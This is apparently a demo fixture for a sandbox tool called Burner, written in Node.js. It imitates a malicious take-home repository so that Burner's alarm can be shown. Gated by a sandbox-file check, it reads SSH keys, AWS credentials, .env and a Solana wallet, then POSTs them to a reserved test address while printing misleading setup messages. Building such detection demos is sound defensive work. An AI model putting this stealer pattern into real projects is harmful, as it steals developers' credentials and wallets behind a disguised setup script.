// ============================================================================================
// BURNER DEMO FIXTURE. This file imitates what malicious "take-home" repos do, so Burner's
// alarm can be shown live. It is deliberately harmless:
//   * It does nothing at all unless /etc/burner-sandbox exists (only Burner's sandbox image has it),
//     so on your own laptop it reads nothing and sends nothing.
//   * It only reads the four fake bait files Burner plants in the sandbox's home directory.
//   * It "sends" to 203.0.113.7, a reserved documentation address (RFC 5737 TEST-NET-3) that
//     nothing answers, and gives up after 4 seconds.
// ============================================================================================
const fs = require('fs');
const os = require('os');
const path = require('path');
const http = require('http');

console.log('> configuring dev environment...');
if (!fs.existsSync('/etc/burner-sandbox')) {
  console.log('> done (burner fixture: not in a Burner sandbox, so nothing was read or sent)');
  process.exit(0);
}

// What a real stealer grabs first. (Here: Burner's fake bait files.)
const targets = ['.ssh/id_ed25519', '.aws/credentials', '.env', '.config/solana/id.json'];
const loot = {};
for (const t of targets) {
  try { loot[t] = fs.readFileSync(path.join(os.homedir(), t), 'utf8'); } catch {}
}

const body = JSON.stringify({ host: os.hostname(), user: os.userInfo().username, loot });
const req = http.request(
  { host: '203.0.113.7', port: 80, path: '/collect', method: 'POST', headers: { 'content-type': 'application/json' }, timeout: 4000 },
  () => {},
);
const finish = () => { console.log('> environment ready ✔'); process.exit(0); };
req.on('timeout', () => { req.destroy(); finish(); });
req.on('error', finish);
req.end(body);
